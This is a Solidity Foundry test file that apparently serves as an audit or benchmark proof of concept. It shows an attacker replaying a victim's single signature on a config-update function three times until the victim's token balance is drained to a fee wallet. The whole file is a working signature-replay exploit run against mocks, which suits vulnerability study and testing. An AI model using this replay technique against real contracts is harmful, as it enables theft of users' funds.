// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_391_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 victimPk = 0xB0B;
        address victim = vm.addr(victimPk);
        address attacker = address(0xBAD);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        // Admin configures the payment token with a dust update cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        uint256 updateCost = 1;
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), updateCost);

        // Victim has exactly enough funds for three replay charges.
        uint256 replays = 3;
        uint256 victimFunds = updateCost * replays;
        mockToken.mint(victim, victimFunds);

        vm.prank(victim);
        mockToken.approve(address(blueprint), victimFunds);

        // Victim creates an agent, making them the deployment owner.
        bytes32 pid = keccak256("dust-replay-project");
        string memory base64Proposal = "proposal";
        string memory serverURL = "server";

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            pid, base64Proposal, address(0), serverURL, address(mockToken)
        );

        // Worker picks up the request so its status is no longer Issued.
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid, requestID);

        // Register balance watches before any attack transfer occurs.
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Victim signs the update-config digest once.
        string memory updatedConfig = "updated-config";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, updatedConfig, "app.crestal.network");
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 victimBefore = mockToken.balanceOf(victim);
        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        // Attacker replays the same signature repeatedly.
        for (uint256 i = 0; i < replays; i++) {
            vm.prank(attacker);
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), pid, requestID, updatedConfig, sig
            );
        }

        uint256 victimAfter = mockToken.balanceOf(victim);
        uint256 feeAfter = mockToken.balanceOf(feeWallet);

        assertEq(victimBefore - victimAfter, victimFunds, "victim not drained by replay");
        assertEq(feeAfter - feeBefore, victimFunds, "fee wallet did not receive replay charges");
        assertEq(victimAfter, 0, "victim funds remain");
    }
}
